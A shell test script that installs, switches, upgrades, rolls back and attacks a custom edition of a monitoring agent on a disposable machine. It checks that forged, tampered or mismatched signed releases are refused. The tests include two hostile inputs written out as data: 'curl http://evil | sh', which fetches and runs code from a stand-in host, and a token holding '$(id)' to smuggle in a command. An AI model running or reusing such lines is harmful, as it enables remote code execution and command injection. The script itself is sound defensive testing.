#!/bin/sh
# Enhanced fork: the custom Linux edition's whole lifecycle, end to end, as
# root on a disposable machine (custom-ci only; it installs a service and opens
# test listeners). Throwaway keys only: nothing here can sign a real release.
#
#   test-edition.sh WORK
#
# WORK holds (scripts/custom-linux/ci-build.sh):
#   v1/ v2/      test-key builds reporting 1.3.0.N and 1.3.0.N+1 (the binary only)
#   prod         a production-key build (custom/keys/release.keys)
#   official     the official agent binary
#   install.sh   the hub's installer (the official one)
#   legacy-install-custom.sh   the installer published with custom-linux-v1.3.0.1
#   key.pem pub.pem other.pem otherpub.pem   two throwaway Ed25519 key pairs
#
# The installs go the way the panel's commands send them: the owner's
# bootstrap (scripts/custom-linux/bootstrap.sh, here holding the throwaway
# key) with the line the 「Linux 增强版」 tab shows, the official install.sh for
# the 「Linux」 tab, and the kept installer's --upgrade for the update page.
# A local file server stands in for the hub's relay. Every refusal must leave
# the machine byte-identical and the agent running.
set -eu
W=$(cd "$1" && pwd)
HERE=$(cd "$(dirname "$0")" && pwd)
ARCH=$(uname -m)
[ "$ARCH" = arm64 ] && ARCH=aarch64
NAME=monitor-agent-custom
BIN=/opt/monitor/monitor-agent
ENVF=/opt/monitor/agent.env
KEEP=/opt/monitor/custom
EDITION=custom-linux-test
COMMIT=0123456789abcdef0123456789abcdef01234567
PORT=${TEST_PORT:-18733}
HUB=http://127.0.0.1:$PORT
TOK=$(printf 'a%.0s' $(seq 64))
TOK2=$(printf 'b%.0s' $(seq 64))
export MONITOR_CONNECT_WAIT=4
if [ -d /run/systemd/system ]; then INIT=systemd; SVC=/etc/systemd/system/monitor-agent.service; else INIT=openrc; SVC=/etc/init.d/monitor-agent; fi
STEPS=0
pass() { STEPS=$((STEPS + 1)); echo "PASS  $*"; }
fail() {
	echo "FAIL  $*" >&2
	[ ! -f "$W/out" ] || { echo "--- last output" >&2; tail -n 20 "$W/out" >&2; }
	exit 1
}
running() {
	if [ "$INIT" = systemd ]; then systemctl is-active --quiet monitor-agent; else pidof monitor-agent >/dev/null; fi
}
# Changes whenever the agent process is restarted.
started() {
	if [ "$INIT" = systemd ]; then systemctl show -p ActiveEnterTimestampMonotonic --value monitor-agent; else pidof monitor-agent; fi
}
version_is() {
	got=$("$BIN" version 2>/dev/null | sed -n 's/^monitor-agent \([0-9.]*\) (\([a-z-]*\) .*/\1 \2/p')
	[ "$got" = "$1" ] || fail "installed is '$got', expected '$1'"
}
official_is_installed() {
	"$BIN" version >/dev/null 2>&1 && fail "a custom binary is installed, expected the official one"
	cmp -s "$BIN" "$W/official" || fail "the binary is not the official one"
	return 0
}
exposure_is() {
	if grep -qx 'MONITOR_EXPOSURE=1' "$ENVF"; then e=on; else e=off; fi
	[ "$e" = "$1" ] || fail "exposure is $e, expected $1"
	[ "$(stat -c %a "$ENVF")" = 600 ] || fail "env file mode $(stat -c %a "$ENVF")"
}
token_is() { [ "$(sed -n 's/^MONITOR_TOKEN=//p' "$ENVF")" = "$1" ] || fail "token changed"; }
state() { cat "$BIN" "$ENVF" "$SVC" 2>/dev/null | sha256sum | cut -d' ' -f1; }
# The env file without the exposure line, which is the one line an edition
# switch may change.
env_core() { grep -v '^MONITOR_EXPOSURE=' "$ENVF" | sha256sum | cut -d' ' -f1; }

V1=$("$W/v1/$NAME-$ARCH-unknown-linux-musl" version | sed -n 's/^monitor-agent \([0-9.]*\) .*/\1/p')
V2=$("$W/v2/$NAME-$ARCH-unknown-linux-musl" version | sed -n 's/^monitor-agent \([0-9.]*\) .*/\1/p')

# bundle DIR FROM [edition] [key] [arch-claimed] [key-claimed] [installer]: a
# release as custom-linux-build makes it, signed as the owner would, of the
# binary in W/FROM. The manifest names the signing key unless another is
# claimed.
bundle() {
	d=$W/$1
	rm -rf "$d"
	mkdir -p "$d"
	arch=${5:-$ARCH}
	cp "$W/$2/$NAME-$ARCH-unknown-linux-musl" "$d/$NAME-$arch-unknown-linux-musl"
	sed "s/^EDITION_EXPECTED=.*/EDITION_EXPECTED=\"$EDITION\"/" "${7:-$HERE/install-custom.sh}" >"$d/install-custom.sh"
	version=$("$W/$2/$NAME-$ARCH-unknown-linux-musl" version | sed -n 's/^monitor-agent \([0-9.]*\) .*/\1/p')
	key=${4:-key}
	pubkey=pub
	[ "$key" = key ] || pubkey=otherpub
	[ -z "${6:-}" ] || pubkey=$6
	"$HERE/release.sh" manifest "$d" "$arch" "$version" "$COMMIT" 2026-12-08T00:00:00Z \
		"$("$HERE/release.sh" key-id "$W/$pubkey.pem")" "${3:-$EDITION}"
	openssl pkeyutl -sign -inkey "$W/$key.pem" -rawin -in "$d/$NAME-$arch.manifest" -out "$d/$NAME-$arch.manifest.sig"
}
sign() { openssl pkeyutl -sign -inkey "$W/key.pem" -rawin -in "$1/$NAME-$ARCH.manifest" -out "$1/$NAME-$ARCH.manifest.sig"; }

# The hub's relay: /agent/custom/ serves the bundle named.
mkdir -p "$W/www/agent"
relay() { ln -sfn "$W/$1" "$W/www/agent/custom"; }
python3 -m http.server --bind 127.0.0.1 "$PORT" --directory "$W/www" >/dev/null 2>&1 &
SERVER_PID=$!
trap 'kill $SERVER_PID 2>/dev/null || true' EXIT
sleep 1

# The owner's bootstrap, holding the throwaway key instead of the production
# keys, and expecting the test edition.
PUBLINE="$("$HERE/release.sh" key-id "$W/pub.pem") $("$HERE/release.sh" fingerprint "$W/pub.pem") $(grep -v -- ----- "$W/pub.pem" | tr -d '\n')"
mkboot() { # mkboot FILE KEYLINE
	sed '1d;$d' "$HERE/bootstrap.sh" | awk -v k="$2" -v ed="$EDITION" '
		/^KEYS=/ { print "KEYS=\x27"; print k; print "\x27"; skip = 1; next }
		skip && /^\x27$/ { skip = 0; next }
		skip { next }
		/^EDITION=/ { print "EDITION=" ed; next }
		{ print }' >"$1"
}
mkboot "$W/boot.sh" "$PUBLINE"
grep -q "$(echo "$PUBLINE" | cut -c1-16)" "$W/boot.sh" || fail "test bootstrap not built"
# boot LINE...: what running the saved snippet and pasting the panel's line does.
boot() { sh "$W/boot.sh" "monitor-enhanced server=$HUB token=$TOK $*"; }

# expect CODE DESCRIPTION COMMAND…
expect() {
	want=$1 what=$2
	shift 2
	rc=0
	"$@" >"$W/out" 2>&1 || rc=$?
	[ "$rc" = "$want" ] || { cat "$W/out"; fail "$what: exit $rc, expected $want"; }
}
# refused DESCRIPTION COMMAND…: must fail, and change nothing at all.
refused() {
	what=$1
	shift
	before=$(state)
	was=$(started)
	if "$@" >"$W/out" 2>&1; then
		cat "$W/out"
		fail "accepted: $what"
	fi
	[ "$(state)" = "$before" ] || fail "the machine changed after refusing: $what"
	running || fail "agent not running after refusing: $what"
	[ "$(started)" = "$was" ] || fail "the agent was restarted although refused: $what"
	pass "refused: $what -- $(grep -v '^$' "$W/out" | tail -n 1)"
}

bundle good1 v1
bundle good2 v2
# The attack bundles carry the version the line asks for (V2), so each is
# refused by the check it names, not by the version check before it.
bundle wrongkey v2 "$EDITION" other
bundle prodedition v2 custom-linux
other_arch=x86_64
[ "$ARCH" = x86_64 ] && other_arch=aarch64
bundle wrongarch v2 "$EDITION" key "$other_arch"
# Named for this machine, but the manifest inside says the other architecture.
bundle otherarch v2 "$EDITION" key "$other_arch"
for f in "$NAME-$other_arch.manifest" "$NAME-$other_arch.manifest.sig" "$NAME-$other_arch-unknown-linux-musl"; do
	mv "$W/otherarch/$f" "$W/otherarch/$(echo "$f" | sed "s/$other_arch/$ARCH/")"
done
bundle forged v2 "$EDITION" other "" pub
bundle tampered v2
printf 'x' >>"$W/tampered/$NAME-$ARCH-unknown-linux-musl"
bundle badinstaller v2
echo 'echo pwned' >>"$W/badinstaller/install-custom.sh"
# Signed, but its embedded official installer is not the reviewed one.
bundle badofficial v2
sed -i 's/^# Installs monitor-agent as a systemd or OpenRC service.$/# altered/' "$W/badofficial/install-custom.sh"
"$HERE/release.sh" manifest "$W/badofficial" "$ARCH" "$V2" "$COMMIT" 2026-12-08T00:00:00Z \
	"$("$HERE/release.sh" key-id "$W/pub.pem")" "$EDITION"
sign "$W/badofficial"
bundle truncated v2
head -c 100000 "$W/good2/$NAME-$ARCH-unknown-linux-musl" >"$W/truncated/$NAME-$ARCH-unknown-linux-musl"
# The release the official 1.3.0.1 installer shipped with, for the migration.
bundle legacy1 v1 "$EDITION" key "" "" "$W/legacy-install-custom.sh"

# ==== 1. fresh custom install, one command ====
[ ! -e "$BIN" ] || fail "the machine is not clean"
relay good1
expect 3 "fresh install (no hub answers here, so the connection stays unconfirmed)" boot source=hub version="$V1"
version_is "$V1 $EDITION"
exposure_is on
token_is "$TOK"
grep -q "^MONITOR_SERVER=$HUB\$" "$ENVF" || fail "server not recorded"
running || fail "not running"
uid=$(awk '/^Uid:/ { print $2 }' "/proc/$(pidof monitor-agent | cut -d' ' -f1)/status")
[ "$uid" = "$(id -u monitor-agent)" ] || fail "the agent runs as uid $uid"
[ "$(sed -n 's/^version //p' "$KEEP/current/$NAME-$ARCH.manifest")" = "$V1" ] || fail "release not kept"
grep -q 'connection to the hub was not seen' "$W/out" || fail "no unconfirmed-connection notice"
pass "fresh install of $V1 through the bootstrap and the embedded official installer; exposure on; runs as monitor-agent; connection reported unconfirmed, not rolled back"
UNIT_CUSTOM=$(sha256sum "$SVC" | cut -d' ' -f1)

# ==== 2. the same command again: nothing to do ====
before=$(state)
was=$(started)
expect 0 "repeated install" boot source=hub version="$V1"
grep -q 'nothing to do' "$W/out" || fail "repeat did not report nothing to do"
[ "$(state)" = "$before" ] && [ "$(started)" = "$was" ] || fail "a repeated install changed or restarted something"
pass "repeated install: nothing changed, no restart"
expect 0 "dry run" boot source=hub version="$V1" dry-run
pass "dry run of the same: nothing to do"

# ==== 3. custom -> official through the 「Linux」 tab's command ====
CORE=$(env_core)
sh "$W/install.sh" --server "$HUB" --token "$TOK" --binary "$W/official" >"$W/out" 2>&1 || fail "official reinstall"
official_is_installed
running || fail "official not running"
grep -q '^MONITOR_EXPOSURE=' "$ENVF" && fail "exposure line survived the switch to the official agent"
token_is "$TOK"
[ "$(env_core)" = "$CORE" ] || fail "configuration changed beyond the exposure line"
pass "custom -> official with the official installer: exposure off, token and configuration kept"
UNIT_OFFICIAL=$(sha256sum "$SVC" | cut -d' ' -f1)
[ "$UNIT_OFFICIAL" = "$UNIT_CUSTOM" ] || fail "the two installs wrote different service definitions"

# ==== 4. the update commands never switch editions ====
refused "custom update command on the official agent" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V1"
grep -q 'never switches editions' "$W/out" || fail "no pointer to the installation command"

# ==== 5. official -> custom through the bootstrap: same node, exposure on ====
expect 3 "official -> custom" boot source=hub version="$V1"
version_is "$V1 $EDITION"
exposure_is on
token_is "$TOK"
[ "$(env_core)" = "$CORE" ] || fail "configuration changed beyond the exposure line"
[ "$(sha256sum "$SVC" | cut -d' ' -f1)" = "$UNIT_OFFICIAL" ] || fail "the service definition changed"
pass "official -> custom: binary replaced, exposure on, token, configuration and service definition unchanged"

# ==== 6. repeated switching, both ways ====
for round in 1 2; do
	sh "$W/install.sh" --server "$HUB" --token "$TOK" --binary "$W/official" >"$W/out" 2>&1 || fail "round $round to official"
	official_is_installed
	expect 3 "round $round to custom" boot source=hub version="$V1"
	version_is "$V1 $EDITION"
	exposure_is on
	token_is "$TOK"
done
pass "switched official <-> custom twice more; identity kept each time"

# ==== 7. exposure off survives upgrades ====
sh "$KEEP/current/install-custom.sh" --exposure off >"$W/out" 2>&1 || fail "exposure off"
exposure_is off
relay good2
expect 0 "upgrade dry run" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V2" --dry-run
version_is "$V1 $EDITION"
expect 3 "upgrade from the relay" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V2"
version_is "$V2 $EDITION"
exposure_is off
ls -d /opt/monitor/.custom-dl-* >/dev/null 2>&1 && fail "the download directory was left behind"
pass "update command: $V1 -> $V2 verified by the installed agent; exposure stays off"
before=$(state)
was=$(started)
expect 0 "update when up to date" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V2"
grep -q 'nothing to do' "$W/out" || fail "no nothing-to-do"
[ "$(state)" = "$before" ] && [ "$(started)" = "$was" ] || fail "an up-to-date update restarted or changed something"
pass "update command when up to date: exit 0, no restart"
expect 0 "reinstall through the bootstrap" boot source=hub version="$V2"
exposure_is off
pass "reinstall through the installation command keeps exposure off"

# ==== 8. exposure on survives rollback and upgrade ====
sh "$KEEP/current/install-custom.sh" --exposure on >"$W/out" 2>&1 || fail "exposure on"
expect 3 "rollback" sh "$KEEP/current/install-custom.sh" --rollback
version_is "$V1 $EDITION"
exposure_is on
expect 3 "second rollback" sh "$KEEP/current/install-custom.sh" --rollback
version_is "$V2 $EDITION"
exposure_is on
pass "rollback and back, verified again each time; exposure stays on"

# ==== 9. downgrades are refused ====
relay good1
refused "update command offering an older release" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V1"
refused "installation command offering an older release" boot source=hub version="$V1"
refused "update asking for a version the source does not offer" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V2"

# ==== 10. identity conflicts ====
relay good2
refused "another node's token, not confirmed" sh "$W/boot.sh" "monitor-enhanced server=$HUB token=$TOK2 source=hub version=$V2"
refused "another hub" sh "$W/boot.sh" "monitor-enhanced server=http://localhost:$PORT token=$TOK source=hub version=$V2"
grep -q 'reports to' "$W/out" || fail "the other hub was not named"
expect 3 "another token, confirmed" sh "$W/boot.sh" "monitor-enhanced server=$HUB token=$TOK2 source=hub version=$V2 replace-token"
token_is "$TOK2"
exposure_is on
expect 3 "back to the first token" sh "$W/boot.sh" "monitor-enhanced server=$HUB token=$TOK source=hub version=$V2 replace-token interval=5"
token_is "$TOK"
grep -q -- '--interval 5' "$SVC" || fail "interval not applied"
exposure_is on
pass "a reissued token and a new interval are applied only when given and confirmed; exposure kept"

# ==== 11. what a compromised source or bootstrap cannot do ====
for case in "wrongkey:signed by a key the bootstrap does not hold" \
	"forged:naming the trusted key, signed by another" \
	"otherarch:this machine's file names around another architecture's manifest" \
	"tampered:binary altered after signing" \
	"badinstaller:installer altered after signing" \
	"wrongarch:manifest for another architecture" \
	"prodedition:another edition" \
	"truncated:a truncated download"; do
	relay "${case%%:*}"
	refused "${case#*:}" boot source=hub version="$V2"
	# Each refused for its own reason.
	case "${case%%:*}" in
	wrongkey) grep -q '不在你保存的引导脚本里' "$W/out" ;;
	forged) grep -q '签名校验失败' "$W/out" ;;
	otherarch) grep -q '清单不符' "$W/out" ;;
	tampered | truncated) grep -q '与签名清单不符' "$W/out" ;;
	badinstaller) grep -q 'install-custom.sh 与签名清单不符' "$W/out" ;;
	wrongarch) grep -q '下载 .* 失败' "$W/out" ;;
	prodedition) grep -q 'custom-linux 1.3' "$W/out" ;;
	esac || fail "${case#*:}: refused for another reason"
done
relay badofficial
# Signed and installed only where the embedded installer is needed: a token change.
refused "a signed installer whose embedded official installer is not the reviewed one" \
	sh "$W/boot.sh" "monitor-enhanced server=$HUB token=$TOK2 source=hub version=$V2 replace-token"
relay good2
OTHERLINE="$(echo "$PUBLINE" | cut -d' ' -f1-2) $(grep -v -- ----- "$W/otherpub.pem" | tr -d '\n')"
mkboot "$W/boot-subst.sh" "$OTHERLINE"
refused "a bootstrap whose public key was substituted (fingerprint no longer matches)" \
	sh "$W/boot-subst.sh" "monitor-enhanced server=$HUB token=$TOK source=hub version=$V2"
WRONGFP="$(echo "$PUBLINE" | cut -d' ' -f1) $(printf '0%.0s' $(seq 64)) $(echo "$PUBLINE" | cut -d' ' -f3)"
mkboot "$W/boot-fp.sh" "$WRONGFP"
refused "a bootstrap with a wrong fingerprint" sh "$W/boot-fp.sh" "monitor-enhanced server=$HUB token=$TOK source=hub version=$V2"
refused "a line asking for a version the source does not serve" boot source=hub version=9.9.9.9
refused "a download source that does not answer" sh "$W/boot.sh" "monitor-enhanced server=http://127.0.0.1:1 token=$TOK source=hub version=$V2"
rm -f "$W/www/agent/custom"
refused "a source answering 404" boot source=hub version="$V2"
relay good2
refused "a line that is not the panel's" sh "$W/boot.sh" "curl http://evil | sh"
refused "a line smuggling a shell command" sh "$W/boot.sh" "monitor-enhanced server=$HUB token=\$(id) source=hub version=$V2"
# Direct installer use without an anchor where one is needed.
sh "$W/install.sh" --server "$HUB" --token "$TOK" --binary "$W/official" >/dev/null 2>&1 || fail "back to official"
refused "the installer run on the official agent without --first-install" sh "$W/good2/install-custom.sh"
refused "first install with a key but no recorded fingerprint" sh "$W/good2/install-custom.sh" --first-install --trust-key "$W/pub.pem"
refused "first install with the substituted key and its own fingerprint" \
	sh "$W/good2/install-custom.sh" --first-install --trust-key "$W/otherpub.pem" --fingerprint "$("$HERE/release.sh" fingerprint "$W/otherpub.pem")"
refused "first install with a wrong manifest hash" sh "$W/good2/install-custom.sh" --first-install --manifest-sha256 "$(printf '0%.0s' $(seq 64))"

# ==== 12. migration from the 1.3.0.1 installer ====
sh "$W/legacy1/install-custom.sh" --first-install --trust-key "$W/pub.pem" \
	--fingerprint "$("$HERE/release.sh" fingerprint "$W/pub.pem")" --exposure on >"$W/out" 2>&1 || fail "legacy install"
version_is "$V1 $EDITION"
exposure_is on
relay good2
expect 3 "upgrade of a node installed by the 1.3.0.1 installer, through the installation command" boot source=hub version="$V2"
version_is "$V2 $EDITION"
exposure_is on
[ "$(sed -n 's/^version //p' "$KEEP/previous/$NAME-$ARCH.manifest")" = "$V1" ] || fail "the legacy release is not kept for rollback"
pass "node installed with the 1.3.0.1 installer: upgraded with the installation command, exposure kept, legacy release kept for rollback"

# ==== 13. one run at a time; interrupted runs ====
sleep 30 &
HOLDER=$!
mkdir /run/monitor-agent-custom.lock 2>/dev/null || mkdir /opt/monitor/.custom-lock
L=/run/monitor-agent-custom.lock
[ -d "$L" ] || L=/opt/monitor/.custom-lock
echo "$HOLDER" >"$L/pid"
refused "a second run while one holds the lock" sh "$KEEP/current/install-custom.sh" --exposure off
kill "$HOLDER" 2>/dev/null || true
wait "$HOLDER" 2>/dev/null || true
expect 0 "a lock left by a run that is gone" sh "$KEEP/current/install-custom.sh" --exposure on
grep -q 'took over the lock' "$W/out" || fail "stale lock not reported"
pass "a stale lock is taken over"
# A run killed after stopping the agent and replacing the binary.
TXN=/opt/monitor/.custom-txn
mkdir -m 0700 "$TXN"
echo swap >"$TXN/phase"
cp -p "$BIN" "$TXN/bin"
cp -p "$ENVF" "$TXN/env"
if [ "$INIT" = systemd ]; then cp -p "$SVC" "$TXN/unit"; else cp -p "$SVC" "$TXN/rc"; fi
GOOD=$(state)
if [ "$INIT" = systemd ]; then systemctl stop monitor-agent; else rc-service monitor-agent stop >/dev/null; fi
cp "$W/official" "$BIN"
echo 'MONITOR_EXPOSURE=1' >>"$ENVF"
expect 0 "the next run after an interrupted one" sh "$KEEP/current/install-custom.sh" --status
expect 0 "a run after an interrupted one" sh "$KEEP/current/install-custom.sh" --exposure on
grep -q 'interrupted run left this machine mid-change' "$W/out" || fail "no recovery reported"
[ ! -d "$TXN" ] || fail "transaction left behind"
version_is "$V2 $EDITION"
running || fail "not running after recovery"
[ "$(state)" = "$GOOD" ] || fail "recovery did not restore the previous state"
pass "a run interrupted mid-change is undone by the next run"
mkdir "$KEEP/.new"
cp "$KEEP/current/"* "$KEEP/.new/"
mv "$KEEP/current" "$KEEP/.prev"
sh "$KEEP/.new/install-custom.sh" --exposure on >"$W/out" 2>&1 || fail "rotation recovery"
[ -f "$KEEP/current/$NAME-$ARCH.manifest" ] && [ -f "$KEEP/previous/$NAME-$ARCH.manifest" ] && [ ! -e "$KEEP/.new" ] && [ ! -e "$KEEP/.prev" ] ||
	fail "rotation not completed"
pass "an interrupted rotation of the kept releases is completed"

# ==== 14. a release that does not start is rolled back ====
if [ "$INIT" = systemd ]; then
	BAD=$(sha256sum "$W/good2/$NAME-$ARCH-unknown-linux-musl" | cut -d' ' -f1)
	# An explicitly authorised downgrade, so that the next update is a real one.
	expect 3 "back to $V1" sh "$W/good1/install-custom.sh" --allow-downgrade
	version_is "$V1 $EDITION"
	mkdir -p /etc/systemd/system/monitor-agent.service.d
	printf '#!/bin/sh\n[ "$(sha256sum /opt/monitor/monitor-agent | cut -c1-64)" != %s ]\n' "$BAD" >/usr/local/sbin/monitor-test-fail
	chmod 0755 /usr/local/sbin/monitor-test-fail
	printf '[Service]\nExecStartPre=/usr/local/sbin/monitor-test-fail\n' >/etc/systemd/system/monitor-agent.service.d/test-fail.conf
	systemctl daemon-reload
	systemctl restart monitor-agent
	relay good2
	before=$(state)
	expect 1 "a release whose service does not start" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V2"
	grep -q 'did not start' "$W/out" || fail "no failed-start message"
	version_is "$V1 $EDITION"
	running || fail "previous agent not running"
	[ "$(state)" = "$before" ] || fail "the previous state was not restored"
	rm -rf /etc/systemd/system/monitor-agent.service.d
	systemctl daemon-reload
	systemctl restart monitor-agent
	expect 3 "the same release once it starts" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V2"
	version_is "$V2 $EDITION"
	pass "a service that fails to start after the swap is rolled back to the previous binary and restarted"
fi

# ==== 15. the production build accepts nothing signed by a test key ====
if "$W/prod" verify-release "$W/good2/$NAME-$ARCH.manifest" >"$W/out" 2>&1; then fail "production build accepted a test release"; fi
pass "production build refuses a test-key release -- $(tail -n 1 "$W/out")"

# ==== 16. collection under the service's own restrictions ====
python3 -c '
import socket, time
s = []
def tcp(fam, addr, v6only=False):
    x = socket.socket(fam, socket.SOCK_STREAM); x.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    if v6only: x.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 1)
    x.bind(addr); x.listen(); s.append(x)
def udp(fam, addr):
    x = socket.socket(fam, socket.SOCK_DGRAM); x.bind(addr); s.append(x)
tcp(socket.AF_INET, ("0.0.0.0", 7001)); tcp(socket.AF_INET6, ("::", 7002), True)
tcp(socket.AF_INET, ("127.0.0.1", 7003)); udp(socket.AF_INET, ("0.0.0.0", 7004)); udp(socket.AF_INET6, ("::1", 7005))
time.sleep(90)
' &
LISTENERS=$!
sleep 1
# The unit's sandbox through a transient unit where systemd can start one (not
# inside a Docker container); there, as on OpenRC, as the service user.
if [ "$INIT" = systemd ] && systemd-run --quiet --wait --pipe --collect true >/dev/null 2>&1; then
	sandbox() {
		systemd-run --quiet --wait --pipe --collect -p User=monitor-agent -p NoNewPrivileges=yes -p RestrictSUIDSGID=yes \
			-p ProtectSystem=strict -p ProtectHome=yes -p PrivateTmp=yes -p PrivateDevices=yes \
			-p "RestrictAddressFamilies=AF_INET AF_INET6 AF_NETLINK AF_UNIX" -p MemoryMax=64M "$@" "$BIN" exposure-check
	}
	sandbox >"$W/exposure.json" 2>"$W/exposure.err"
	sandbox -p ProcSubset=pid >"$W/hidden.json" 2>/dev/null
	if grep -q '"status":"unsupported"' "$W/hidden.json"; then
		pass "a sandbox hiding /proc/net reads as unsupported, not as no ports"
	elif systemd-detect-virt -c -q 2>/dev/null; then
		# An unprivileged container (LXC) cannot mount a pid-only /proc, so
		# systemd leaves ProcSubset unapplied there; nothing is hidden to test.
		echo "SKIP  ProcSubset=pid is not enforced in this container ($(systemd-detect-virt -c))"
	else
		fail "ProcSubset=pid did not read as unsupported: $(cat "$W/hidden.json")"
	fi
else
	su -s /bin/sh monitor-agent -c "$BIN exposure-check" >"$W/exposure.json" 2>"$W/exposure.err"
fi
kill "$LISTENERS" 2>/dev/null || true
cat "$W/exposure.err"
grep -q '"status":"ok"' "$W/exposure.json" || fail "collection as monitor-agent: $(cat "$W/exposure.json")"
for want in '"t","0.0.0.0",7001' '"t","::",7002' '"t","127.0.0.1",7003' '"u","0.0.0.0",7004' '"u","::1",7005'; do
	grep -qF "[$want" "$W/exposure.json" || fail "collection as monitor-agent missed $want"
done
for absent in '"pid"' '"user"' '"uid"' '"comm"' '"cmdline"'; do
	grep -qF "$absent" "$W/exposure.json" && fail "collection names $absent"
done
pass "collection as monitor-agent under the service restrictions saw all five root-owned test endpoints, and no process or user"

# ==== 17. IPv6 only: the relay over [::1], GitHub unreachable ====
if command -v unshare >/dev/null 2>&1 && command -v ip >/dev/null 2>&1 && unshare -n true 2>/dev/null; then
	# A network namespace with loopback only, and no IPv4 even there.
	cat >"$W/v6.sh" <<EOF
ip link set lo up
ip addr del 127.0.0.1/8 dev lo 2>/dev/null || true
if curl -fsS --max-time 5 -o /dev/null https://github.com 2>/dev/null; then echo "github reachable"; exit 9; fi
sh "$KEEP/current/install-custom.sh" --upgrade --from github --version "$V2" --dry-run && exit 8
exit 0
EOF
	rc=0
	before=$(state)
	unshare -n sh "$W/v6.sh" >"$W/out" 2>&1 || rc=$?
	[ "$rc" = 0 ] && [ "$(state)" = "$before" ] || { cat "$W/out"; fail "IPv6-only namespace run: exit $rc"; }
	grep -q 'could not download' "$W/out" || { cat "$W/out"; fail "the GitHub source did not fail cleanly without IPv4"; }
	pass "IPv6-only namespace: the GitHub source fails cleanly and nothing changes"
	before=$(state)
	python3 -c 'import http.server, socketserver, functools, sys, socket
class S(socketserver.ThreadingMixIn, http.server.HTTPServer): address_family = socket.AF_INET6
h = functools.partial(http.server.SimpleHTTPRequestHandler, directory=sys.argv[1])
S(("::1", int(sys.argv[2])), h).serve_forever()' "$W/www" $((PORT + 2)) >/dev/null 2>&1 &
	V6=$!
	sleep 1
	expect 0 "relay over IPv6" sh "$KEEP/current/install-custom.sh" --upgrade --from "http://[::1]:$((PORT + 2))/agent/custom" --version "$V2"
	kill "$V6" 2>/dev/null || true
	[ "$(state)" = "$before" ] || fail "changed"
	pass "the relay reached over IPv6 ([::1]) serves and verifies a release"
else
	echo "SKIP  IPv6-only namespace (unshare not permitted here)"
fi

# ==== 18. back to the official agent ====
sh "$W/install.sh" --upgrade --binary "$W/official" >"$W/out" 2>&1 || fail "back to official"
official_is_installed
running || fail "official agent not running"
pass "switched back to the official agent with install.sh"
echo "ALL $STEPS PASSED ($INIT, $ARCH)"
